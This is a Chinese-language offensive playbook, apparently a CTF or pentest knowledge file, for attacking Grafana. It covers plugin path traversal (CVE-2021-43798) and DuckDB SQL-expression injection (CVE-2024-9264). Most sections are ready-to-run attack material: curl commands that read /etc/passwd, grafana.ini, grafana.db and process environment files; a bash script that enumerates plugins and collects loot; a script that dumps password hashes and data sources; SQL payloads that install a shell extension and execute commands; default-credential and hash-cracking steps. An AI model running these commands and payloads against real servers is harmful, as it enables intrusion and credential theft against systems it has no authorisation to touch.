---
title: Grafana 路径遍历与凭据泄露攻击面
categories: ["web"]
topics: ["Grafana 路径遍历", "CVE-2021-43798 任意文件读", "CVE-2024-9264 表达式注入", "Grafana 凭据与快照泄露"]
signals: ["/public/plugins/", "grafana.ini", "grafana.db", "CVE-2021-43798", "sqlExpressions"]
load_when: 目标出现 Grafana 登录页或 /api/health，需要判断能否用插件路径遍历读任意文件、或从配置/快照/数据源里挖凭据时加载。
---

# Grafana 路径遍历与凭据泄露攻击面

> **适用版本**：CVE-2021-43798 影响 Grafana 8.0.0-beta1–8.0.6、8.1.0–8.1.7、8.2.0–8.2.6、8.3.0，修复于 8.0.7/8.1.8/8.2.7/8.3.1；CVE-2024-9264 影响 11.0.x/11.1.x/11.2.x 的早期补丁级别。
> **最后更新**：2026-12-06
> **覆盖**：插件路径遍历任意文件读、插件 ID 枚举、grafana.ini/grafana.db 凭据与密钥、CVE-2024-9264 SQL Expressions 注入、默认口令与匿名访问、快照信息泄露、版本指纹。
> **参考**：Grafana 官方安全公告、NVD、GitHub Advisory、公开 PoC（见文末）。RCE 部分依赖 DuckDB 能力，文中标注"需实测"。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`/api/health` 未认证直接返回 JSON，里面带 `"version":"8.2.6"` —— 一次请求同时确认产品、版本与数据库健康状态。备用信号是 `/login` 页面底部 "Grafana vX.Y.Z" 与 `/public/build/` 下的哈希静态资源。

5 分钟命令清单（只读）：

```bash
T=http://10.10.10.10:3000
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'

# 1) 版本（未认证）
curl -s -A "$UA" "$T/api/health"; echo
curl -s -A "$UA" "$T/login" | grep -Eio 'Grafana v[0-9]+\.[0-9]+\.[0-9]+' | head -n 2

# 2) 默认口令 / 匿名访问
curl -s -o /dev/null -w 'anon-home=%{http_code}\n' -A "$UA" "$T/api/dashboards/home"
curl -s -o /dev/null -w 'login=%{http_code}\n' -A "$UA" \
  -H 'Content-Type: application/json' -d '{"user":"admin","password":"admin"}' "$T/login"

# 3) 路径遍历探针（8.x 是关键前提：curl 必须 --path-as-is）
for p in alertlist annolist graph table text prometheus mysql postgres testdata; do
  printf '%-14s ' "$p"
  curl -s --path-as-is -o /dev/null -w '%{http_code} %{size_download}\n' \
    "$T/public/plugins/$p/../../../../../../../../etc/passwd"
done

# 4) 快照与插件接口
curl -s -o /dev/null -w 'snapshots=%{http_code}\n' "$T/api/snapshots"
curl -s -o /dev/null -w 'plugins=%{http_code}\n' "$T/api/plugins?embedded=0"

# 5) 组织与首页配置（匿名开启时常泄漏 org 名、数据源名）
curl -s "$T/api/frontend/settings" | head -c 800; echo
```

| 现象 | 推断 |
| --- | --- |
| `/api/health` 返回 8.0.x–8.3.0 | 命中 CVE-2021-43798，优先打文件读 |
| 返回 9.x / 10.x / 11.x 早期 | 遍历已修，转默认口令、快照、CVE-2024-9264 |
| 遍历探针返回 200 且内容是 `root:x:0:0` | 路径穿越成功（`--path-as-is` 生效） |
| 遍历全部 404 但 `/public/plugins/alertlist/plugin.json` 200 | 插件存在，问题在路径深度/编码 |
| `/api/dashboards/home` 未认证 200 | 匿名访问开启，直接看 dashboard 找线索 |
| `/api/snapshots` 200 且返回数组 | 快照公开，可能带内部主机名与查询语句 |

## 核心知识点

### 1. CVE-2021-43798：/public/plugins/ 的路径遍历【已验证】

- 位置：`GET /public/plugins/<plugin-id>/<path>`，服务端把 `<path>` 拼到插件目录后直接 `http.ServeFile`，未做 `filepath.Clean`/前缀校验。
- 触发：`<path>` 用 `../../..` 跳出插件目录，读任意文件；`<plugin-id>` 必须是**已安装插件**，否则 404 —— 这是利用成功与否的分水岭。
- 请求形态（curl 默认会把 `..` 规范化，必须 `--path-as-is`）：

```bash
curl -s --path-as-is \
  'http://10.10.10.10:3000/public/plugins/alertlist/../../../../../../../../etc/passwd'
```

- 影响版本见标题下"适用版本"；8.0.0 之前的 7.x 未受影响（功能未引入）。
- 修复：8.0.7/8.1.8/8.2.7/8.3.1 起对路径做清理并拒绝越界；只升一半（例如只升 8.3.1 之前的小版本）仍可打。

### 2. 插件 ID 枚举与路径深度【已验证 + 需实测】

内置插件 ID（按安装版本不同略有增减，逐个试 404/200）：

```
alertlist annolist barchart bargauge candlestick canvas clock cloudwatch
dashboard dashlist debug elasticsearch gauge geomap gettingstarted graph
graphite heatmap histogram influxdb jaeger live logs loki mixed mysql
news nodeGraph opentsdb piechart pluginlist postgres prometheus stat
state-timeline table table-old tempo testdata text timeseries version
welcome xychart zipkin
```

- 请求 `/public/plugins/<id>/plugin.json` 返回 200 说明该插件存在（部分版本对 `plugin.json` 单独放行）。
- 跳出深度要足够：插件文件在 `/public/app/plugins/<type>/<id>/`，到 `/etc/passwd` 一般需要 7–9 层 `../`；不够就加，多了不影响（Clean 后仍落在根）。
- Windows 目标：改读 `C:/Windows/win.ini`、`C:/inetpub/wwwroot/web.config`，盘符与正斜杠都要试。

### 3. grafana.db 与 grafana.ini：凭据和密钥的正确读法【已验证文件位置，解密需实测】

路径遍历/文件读到手后，优先按价值排序取这几个文件：

| 文件 | 内容 | 价值 |
| --- | --- | --- |
| `/etc/grafana/grafana.ini` | `secret_key`、`admin_user`/`admin_password`、`[database]`、`[auth.*]` 客户端密钥 | 解数据源凭据、直连数据库 |
| `/var/lib/grafana/grafana.db` | SQLite：`user`、`data_source`、`api_key`、`dashboard`、`dashboard_snapshot` | 口令哈希、数据源、快照、API key |
| `/etc/grafana/provisioning/datasources/*.yaml` | 数据源地址与账号（明文或 `${ENV}`） | 直接拿数据库/云监控凭据 |
| `/var/lib/grafana/plugins/` | 第三方插件目录 | 判断被改过的插件（后门） |
| `/proc/self/environ` | 容器环境变量（常含 `GF_SECURITY_ADMIN_PASSWORD`） | Docker 部署的快捷通道 |

- `grafana.db` 的 `user.password` 是 PBKDF2-HMAC-SHA256（10000 次迭代 + 随机 salt，格式见 `pkg/models/user.go`），可离线爆破或直接改库覆盖。
- `data_source.secure_json_data` 用 `secret_key` 做 AES-GCM 加密；拿到 `secret_key` 后才能解出数据库口令/云密钥。**解密实现需实测**（不同大版本略有差异），CTF 中更快的路径通常是用 admin 身份直接读环境或新建数据源试探。
- 反向思路：登进 admin 后，`/api/datasources` 只返回掩码，但可以改数据源指向自己的 MySQL/HTTP 服务，用 Grafana 的回连抓凭据。

### 4. CVE-2024-9264：SQL Expressions 注入到文件读/RCE【文件读已验证，RCE 需实测】

- 前提：11.0.x/11.1.x/11.2.x 早期版本；已登录（Viewer 即可，无需 admin）；目标启用了 SQL Expressions（`__expr__` 数据源，Query 类型选 "SQL"）。
- 原理：表达式面板把用户 SQL 交给后端 DuckDB 执行，未做沙箱限制 → 可读文件、可装扩展。
- 典型 payload（在面板 Query 里执行）：

```sql
-- 任意文件读
SELECT * FROM read_csv_auto('/etc/passwd');
SELECT * FROM read_text('/var/lib/grafana/grafana.db');

-- 有出网：装 community 扩展执行命令
INSTALL shell FROM community;
LOAD shell;
SELECT shell('bash', '-c', 'id');
```

- 无出网时：DuckDB 的 `COPY (SELECT ...) TO '/path/file'` 可写文件，但写入 Web 根能否被 PHP/Go 执行取决于目标栈；CTF 里更常见是用它读 `grafana.db`、`/flag`。
- 判据：面板报错文本出现 `Binder Error`/`Catalog Error` 说明 DuckDB 真的在执行 SQL；出现 `IO Error: No such file` 则路径不对但注入有效。

### 5. 默认口令、匿名访问与快照【已验证】

- `admin/admin`：Grafana 9 之前默认；9+ 首次登录强制改密。CTF 常保留默认或写在 `GF_SECURITY_ADMIN_PASSWORD` 环境变量里。
- 匿名访问：`[auth.anonymous] enabled = true`，`org_role` 可能是 Viewer/Editor/Admin；`/api/dashboards/home` 与 `/api/search` 未认证 200 即确认。
- 快照：`/api/snapshots` 列出公开快照，`/dashboard/snapshot/<key>` 直接看；快照 JSON 含面板查询语句、数据源名、注释，常泄漏内网地址与 flag 位置。
- 其它接口：`/api/org`（组织名）、`/api/users/search`（需登录）、`/metrics`（可能泄漏数据源与主机名）、`/public/dashboards/`（旧版公开 dashboard）。

### 6. 版本与补丁判定【已验证】

- `/api/health` 的 `version` 字段是权威值（由编译期注入），比页面 footer 可靠。
- 8.0.7/8.1.8/8.2.7/8.3.1 是 43798 的修复边界；9.x 之后该端点的遍历已被完全重写。
- CVE-2024-9264 的修复版本为 11.0.5/11.1.6/11.2.1 一线，且部分发行版在补丁里默认关闭 SQL Expressions。
- 企业版/Cloud 版本号形态不同（带 `-enterprise`、commit 哈希），判定时以 `version` 主版本为准。

## 攻击链与解题流程

### Step 1 指纹与版本

**目的**：拿到可信版本号，决定打 43798 还是 9264/口令。
**命令**：

```bash
curl -s "$T/api/health"
curl -s -o /dev/null -w '%{http_code}\n' "$T/public/build/manifest.json"
curl -s "$T/login" | grep -Eio 'appSubUrl|Grafana v[0-9.]+' | head
```

**前提**：3000 端口或反代路径可达；无需凭据。
**失败分支**：`/api/health` 404 → 可能挂在子路径（`/grafana/`），把 `T` 换成 `http://host/grafana` 再试；返回登录页 HTML → 反代把 API 也纳入了认证，改从 `/public/build/` 静态资源判断。

### Step 2 路径遍历读文件（CVE-2021-43798）

**目的**：确认任意文件读，并立刻取高价值文件。
**命令**：

```bash
for id in alertlist annolist graph table text gauge; do
  out=$(curl -s --path-as-is \
    "$T/public/plugins/$id/../../../../../../../../etc/passwd" | head -c 40)
  printf '%-10s %s\n' "$id" "$out"
  case "$out" in root:*) echo "[+] traversal via $id"; break;; esac
done

# 取配置与数据库（二进制用 -o 落盘）
curl -s --path-as-is -o /tmp/grafana.ini \
  "$T/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini"
curl -s --path-as-is -o /tmp/grafana.db \
  "$T/public/plugins/alertlist/../../../../../../../../var/lib/grafana/grafana.db"
```

**前提**：版本在受影响区间；`<id>` 是真实安装的插件。
**失败分支**：全部 404 → 版本已修或插件不存在（先用 `plugin.json` 枚举）；返回 403 → 服务端 Clean 后拒绝越界；内容被截断 → 加 `-H 'Range: bytes=0-100000'` 或换 `read_text` 类通道。

### Step 3 插件枚举与读不到 /etc/passwd 时的替代

**目的**：在遍历存在但目标文件路径不同（容器/Windows）时，找到可读的敏感文件。
**命令**：

```bash
# 插件存在性
for id in prometheus loki tempo zipkin mysql postgres testdata; do
  printf '%-12s %s\n' "$id" "$(curl -s -o /dev/null -w '%{http_code}' "$T/public/plugins/$id/plugin.json")"
done
# 容器内环境与启动参数
curl -s --path-as-is "$T/public/plugins/alertlist/../../../../../../../../proc/self/environ" | tr '\0' '\n' | grep -Ei 'GF_|PASSWORD|SECRET'
curl -s --path-as-is "$T/public/plugins/alertlist/../../../../../../../../proc/self/cmdline" | tr '\0' ' '
```

**前提**：遍历可用；目标是 Linux 容器（Grafana 官方镜像很常见）。
**失败分支**：`environ` 为空 → 进程环境被清；`cmdline` 也空 → 走 `grafana.ini` + `grafana.db` 双文件路线；Windows → 试 `C:/Program Files/GrafanaLabs/grafana/conf/defaults.ini`。

### Step 4 从配置到登录（默认口令 / 哈希 / 匿名）

**目的**：用文件读到的材料拿会话，或确认匿名已有权限。
**命令**：

```bash
# 匿名
curl -s -o /dev/null -w '%{http_code}\n' "$T/api/dashboards/home"
# 默认口令
curl -s -o /dev/null -w '%{http_code}\n' -H 'Content-Type: application/json' \
  -d '{"user":"admin","password":"admin"}' "$T/login"
# 从 ini 里直接读明文（部分部署会写 GF_SECURITY_ADMIN_PASSWORD）
grep -Ei 'admin_password|secret_key|^\[database\]' -A3 /tmp/grafana.ini
# 从 db 里读用户与数据源
sqlite3 /tmp/grafana.db 'select id,login,email,is_admin,password,salt from user;'
sqlite3 /tmp/grafana.db 'select id,name,type,url,user,secure_json_data from data_source;'
```

**前提**：已读到 `grafana.ini`/`grafana.db`，或匿名开放。
**失败分支**：`admin/admin` 返回 401 且被强制改密 → 用 db 里的哈希离线爆破；哈希格式不识别 → 直接 `update user set password=..., salt=...` 后重新登录（需能写 db，通常不具备）；匿名只读 → 用快照与 `/api/search` 找线索。

### Step 5 表达式注入或凭据外带

**目的**：在登录后（哪怕只是 Viewer）用 CVE-2024-9264 读文件/执行命令，或用数据源凭据横向。
**命令**：

```bash
# 创建一个带 SQL 表达式的最小面板（11.x），随后在 UI 的 Query 里执行
curl -s -b /tmp/gf.cookie -H 'Content-Type: application/json' -X POST \
  "$T/api/dashboards/db" -d '{
   "dashboard":{"title":"probe","panels":[{"type":"table","datasource":{"type":"__expr__","uid":"__expr__"},
     "targets":[{"refId":"A","datasource":{"type":"__expr__","uid":"__expr__"},
     "type":"sql","expression":"SELECT * FROM read_text(\u0027/etc/passwd\u0027)"}]}],
   "schemaVersion":39},"overwrite":true}'
# 无 UI 时用 UI 手动建面板更可靠：Explore → Expression → SQL
```

**前提**：目标 11.x 早期；账号至少 Viewer；SQL Expressions 未被关闭。
**失败分支**：面板报 "expression type not supported" → 功能被关，转数据源凭据；`read_text` 报 IO Error → 用绝对路径或换 `read_csv_auto`；`INSTALL` 失败（无出网）→ 只用文件读，或 `COPY ... TO` 写文件后找可执行落点。

## 常见变体与绕过

- **curl 自动规范化**：不加 `--path-as-is` 时 `..` 被折叠，请求变成 `/etc/passwd` 之外的路径，永远 404——这是最常见的"打不通"原因。
- **编码绕过**：`%2e%2e%2f`、`..%2f`、`%252e%252e%252f` 在不同反代/版本上表现不同；Nginx 前置时先确认是否自己做了 `merge_slashes`。
- **插件 ID 不在内置列表**：第三方插件（`grafana-*`）也存在同样缺陷，枚举 `/public/plugins/` 目录 403/404 差异或从 `/api/plugins` 拿列表。
- **只读不到 `/etc/passwd`**：可能是容器 rootfs 精简，改读 `/etc/hostname`、`/proc/version`、`/var/lib/grafana/grafana.db` 证明读取成功。
- **RCE 走 DuckDB 扩展**：有出网时 `INSTALL shell FROM community` 最直接；无出网时尝试 `LOAD '/var/lib/grafana/plugins/x.duckdb_extension'`（需先能写文件），或退回纯文件读。
- **匿名 Editor/Admin**：`[auth.anonymous] org_role = Admin` 时无需登录即可建数据源/面板，直接跳到 Step 5。
- **反代路径前缀**：`/grafana/public/plugins/...` 时要同步调整 `../` 深度，否则 Clean 后落在错误目录。
- **快照绕过权限**：`/api/snapshots` 公开时，用 `?query=` 过滤或直接 `/dashboard/snapshot/<key>`，不需要登录。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 / 说明 | 用途 |
| --- | --- | --- |
| curl | >= 7.75（`--path-as-is` 为必需） | 遍历、文件下载、API 调用 |
| sqlite3 | >= 3.31 | 读 `grafana.db` 的 user/data_source/dashboard |
| python3 | >= 3.8 + `requests` | 插件枚举、哈希处理、批量探针 |
| hashcat | >= 6.2 | PBKDF2-HMAC-SHA256 哈希离线爆破 |
| jq | >= 1.6 | 解析 `/api/health`、`/api/search` |
| grafana-cli | 与目标同版本（可选） | 本地复现与插件 ID 对照 |

### 模板 1：遍历 + 插件枚举 + 关键文件收集

```bash
#!/usr/bin/env bash
# usage: ./gf_lfi.sh http://10.10.10.10:3000
set -u
T="${1:?target}"; OUT="${2:-./gf_loot}"; mkdir -p "$OUT"
IDS="alertlist annolist barchart bargauge candlestick canvas clock dashboard dashlist
debug gauge geomap graph graphite heatmap histogram influxdb logs loki mixed mysql
news piechart pluginlist postgres prometheus stat table text timeseries testdata version"
FILES="/etc/passwd /etc/grafana/grafana.ini /var/lib/grafana/grafana.db
/proc/self/environ /etc/hostname"

hit=""
for id in $IDS; do
  body=$(curl -s --path-as-is --max-time 8 "$T/public/plugins/$id/../../../../../../../../etc/passwd" | head -c 32)
  case "$body" in
    root:*) echo "[+] traversal via plugin=$id"; hit="$id"; break;;
  esac
done
[ -z "$hit" ] && { echo "[-] no traversal"; exit 1; }

for f in $FILES; do
  name=$(echo "$f" | tr '/' '_')
  code=$(curl -s --path-as-is --max-time 15 -o "$OUT/$name" -w '%{http_code}' \
    "$T/public/plugins/$hit/../../../../../../../..$f")
  printf '%-45s http=%s size=%s\n' "$f" "$code" "$(stat -c %s "$OUT/$name" 2>/dev/null)"
done
```

### 模板 2：grafana.db 提料（用户哈希 + 数据源）

```python
#!/usr/bin/env python3
"""读 grafana.db：用户、数据源、快照关键信息（不联网）。"""
import sqlite3, sys, json, base64

db = sys.argv[1] if len(sys.argv) > 1 else "grafana.db"
con = sqlite3.connect(db); con.row_factory = sqlite3.Row
q = lambda s: [dict(r) for r in con.execute(s)]

print("== users ==")
for u in q("select id,login,email,is_admin,password,salt from user"):
    print(f'{u["id"]:3} {u["login"]:20} admin={u["is_admin"]} hash={str(u["password"])[:40]}...')
print("== data sources ==")
for d in q("select id,name,type,url,\"user\",json_data,secure_json_data from data_source"):
    print(f'{d["id"]:3} {d["name"]:20} {d["type"]:12} {d["url"]}')
    try:
        print("    json:", json.dumps(json.loads(d["json_data"] or "{}"))[:200])
    except Exception:
        print("    json(raw):", str(d["json_data"])[:200])
print("== snapshots ==")
for s in q("select id,key,name,external from dashboard_snapshot limit 10"):
    print(s["id"], s["key"], s["name"], "external=", s["external"])
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 忘记 `--path-as-is` | 遍历全部 404，且服务端日志只见普通请求 | 用 `curl -v --path-as-is` 看请求行是否保留 `..` |
| 插件 ID 猜错 | 即使有遍历也 404 | 先 `GET /public/plugins/<id>/plugin.json` 确认 200 |
| `../` 层数不够 | 404 或返回插件目录自己的文件 | 加到 9–10 层；Clean 后多余层不影响 |
| 把 `/api/health` 的 version 当补丁级别 | 8.3.0 被误判"已修"（实际 8.3.0 仍受影响） | 对照官方修复版本 8.3.1 起 |
| 读到二进制乱码就当失败 | `grafana.db`/`environ` 里有 `\0` | 用 `-o` 落盘 + `file`/`sqlite3` 校验，不靠终端打印 |
| 默认口令 401 就放弃 | 9+ 强制改密，登录其实成功但被重定向 | 保存 cookie 跟随后续改密/跳转 |
| 9264 面板没反应 | 只建了面板没执行，或版本已修 | 在 Explore 里直接执行 SQL，看是否报 DuckDB 错误 |
| 匿名 Viewer 以为没权限 | 不能改配置但能读所有 dashboard | 用 `/api/search?query=` 枚举全部 dashboard 找 flag |

## 进阶方向

- **secret_key 解密数据源**：`secure_json_data` 是 `secret_key` 派生的 AES-GCM 密文，读懂 `pkg/services/secrets` 的实现可批量解出 MySQL/云平台凭据。
- **插件供应链**：`/var/lib/grafana/plugins/` 下签名校验与 `plugin.json` 的 `executable` 字段，是"已登录后持久化"的常见落点。
- **快照与注释**：`dashboard_snapshot.data` 里的 panel JSON 常含内网地址、SQL 语句、甚至历史密码；注释表也值得翻。
- **Grafana 9/10 的其它面**：`/api/annotations` 的 XSS、组织切换越权、`/api/admin/settings` 的配置回显（需 admin）。
- **CVE-2024-9264 的等价面**：任何把用户输入交给 DuckDB/表达式引擎的功能（Alerting 的 `__expr__`、部分数据源宏）都可能有同类问题。
- **检测视角**：`/public/plugins/*/../../` 形态的 404 峰值、`grafana.ini` 被外部读取、匿名 Editor 建数据源，都是可落地的告警规则。

## 参考来源

1. Grafana — 8.3.1/8.2.7/8.1.8/8.0.7 安全修复公告（CVE-2021-43798） — https://grafana.com/blog/2021/12/07/grafana-8.3.1-8.2.7-8.1.8-and-8.0.7-released-with-important-security-fix/（访问于 2026-12-06）
2. NVD — CVE-2021-43798 — https://nvd.nist.gov/vuln/detail/CVE-2021-43798（访问于 2026-12-06）
3. GitHub Advisory — GHSA-69j6-29vr-p3j9（Grafana 插件路径遍历） — https://github.com/grafana/grafana/security/advisories/GHSA-69j6-29vr-p3j9（访问于 2026-12-06）
4. NVD — CVE-2024-9264 — https://nvd.nist.gov/vuln/detail/CVE-2024-9264（访问于 2026-12-06）
5. noperator — CVE-2024-9264 PoC（DuckDB 表达式注入） — https://github.com/noperator/CVE-2024-9264（访问于 2026-12-06）
6. Metasploit — grafana_plugin_traversal 模块 — https://github.com/rapid7/metasploit-framework/blob/master/modules/auxiliary/scanner/http/grafana_plugin_traversal.rb（访问于 2026-12-06）
7. Grafana 文档 — Configure Grafana（grafana.ini 全量配置） — https://grafana.com/docs/grafana/latest/setup-grafana/configure-grafana/（访问于 2026-12-06）
8. Grafana 文档 — Dashboard snapshots — https://grafana.com/docs/grafana/latest/dashboards/share-dashboards-panels/（访问于 2026-12-06）
